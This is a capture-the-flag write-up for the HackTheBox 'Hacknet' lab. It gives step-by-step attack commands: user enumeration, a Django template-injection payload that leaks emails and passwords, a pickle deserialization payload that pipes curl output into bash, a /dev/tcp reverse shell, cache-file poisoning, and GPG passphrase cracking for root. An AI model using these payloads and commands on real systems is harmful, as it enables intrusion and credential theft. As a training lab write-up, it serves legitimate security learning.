# Hacknet
#HTB #lab #Level-Medium #Linux #SSTI  #Credential_dumping #User_enumeration #Broken_access_control #RCE #pickle #Python_exploit  #django #GPG #JohnTheRipper #T1594 #T1190 #T1555  #T1078 #T1211 #T1574 #T1552 #T1110

# Port scan

Results:

- Port 22: SSH (OpenSSH 8.9p1 Ubuntu)
- Port 80: HTTP (Nginx 1.22.1)

# Web enumeration

Browse http://hacknet.htb/explore -- it's a social media platform with posts, likes, comments.

- Register a user account (e.g., username: testuser, password: testpass).

- Enumerate endpoints with Gobuster:

   
```bash
gobuster dir -u http://hacknet.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,js,php,txt
```

Discovered:
	- /explore (main page)
	- /profile/'id'
	- /like/'id'
	- /likes/'id'
	- /comments/'id'
	- /commit (POST for connents)

Source code python analysis shows jQuery AJAX calls to theses endpoints.

# User enumeration

Users can be enumerated via GET requests to /profile/{id}:

```bash
for i in {1..26}; do curl -s http://hacknet.htb/profile/$i -b "sessionid=<your_session_id>" | grep 'title>' | sed 's/.*- \(.*\)<\/title>/\1/'; done
```

This generates a list of usernames. Save to a file (e.g., users.txt).

# Vulnerability Discovery

Focus on likes functionality:

Clicking likes loads /likes/<post_id> which returns HTML with user avatars and titles as usernames.
The template is vulnerable to SSTI because usernames are inserted without proper escaping in Django templates.

Test SSTI by changing username to payloads like {{user.0.email}} or {{user.0.password}}.

Like a post and load /likes/<post_id>.
Hover over your avatar → title leaks data from interacting users.

Example request:

```HTTP
GET /likes/14 HTTP/1.1
Host: hacknet.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://hacknet.htb/explore
X-Requested-With: XMLHttpRequest
Connection: keep-alive
Cookie: csrftoken=t94Mh8t9BukhUGFLS0NrQIlEgWU9O9Xp; sessionid=6tm7foe8jn7iw04rooskaquu6r53c0t4
Priority: u=0
```

Response snippet:

```HTTP
<div class="likes-review-item"><a href="/profile/28"><img src="/media/profile.png" title="<shadowmancer@cypherx.com>"></a></div>
```

This dumps emails and passwords for all users except backdoor_bandit (no interactions).

# Foothold

### Exploit SSTI for Credential Leak

```text
1. Dump data from interacting users on various posts using payloads: {{user.<index>.email}} and {{user.<index>.password}}.
2. Test leaked creds with Hydra for brute-force on SSH (no success directly).
3. Review profiles one by one to find interactions with backdoor_bandit.
4. Add yourself as a contact to deepdive's profile using leaked credentials (allows access to private posts).
5. Backdoor_bandit's only liked post is on deepdive's profile.
6. Like that post yourself.
7. Reload /likes/<post_id> with SSTI payload → leak backdoor_bandit's data.

Leaked creds:

- backdoor_bandit: <password>
```

# Access as Mikey

Use the creds for SSH (maps to mikey user):

```bash 
ssh mikey@hacknet.htb
```

User flag: cat /home/mikey/user.txt

# Privilege Escalation to Sandy

Enumeration as Mikey

Check sudo, SUID

```bash
find / -perm -4000 2>/dev/null -ls
```

No interesting SUIDs.
Discover /var/tmp/django_cache is world-writable.
Django uses FileBasedCache with pickle serialization (insecure deserialization).


# Exploit Pickle RCE

Generate pickle payload on local machine (base64-encoded for easy transfer):

```python
import pickle
import base64

class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ("curl 10.10.xx.xx|bash",),)

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload.decode())
```

Host HTTP server on attacker (port 80) with rev.sh as index.html:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.xx.xx/4444 0>&1
```
```shell
python3 -m http.server 80
```

Listener:

```bash
nc -lvnp 4444
```

On victim (/var/tmp/django_cache):
Navigate web (/explore) to generate .djcache files.
Flood with payload:

```bash
for i in $(ls *.djcache); do rm -f $i; echo '<YOUR_BASE64>' | base64 -d > $i; chmod 777 $i; done
```

Navigate web again → RCE as sandy.

# Privilege Escalation to Root

Enumeration as Sandy

Find encrypted backups in /home/sandy or /var/www/HackNet/backups: backup01.sql.gpg, backup02.sql.gpg.
Private key in ~/.gnupg/private-keys-v1.d/armored_key.asc.

## Crack GPG Passphrase

Exfiltrate armored_key.asc and backups (SCP or copy to web root).
On attacker:

```bash
gpg2john armored_key.asc > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Import and decrypt:

```bash
gpg --import armored_key.asc
gpg --decrypt backup01.sql.gpg > backup01.sql
gpg --decrypt backup02.sql.gpg > backup02.sql
<SNIP>
```

Grep for passwords:

```bash
grep -i password backup02.sql
```

The password that root has for MySQL is the same one it uses for the system.

# Access as Root

```bash
$ su root
$ cat /root/root.txt
```


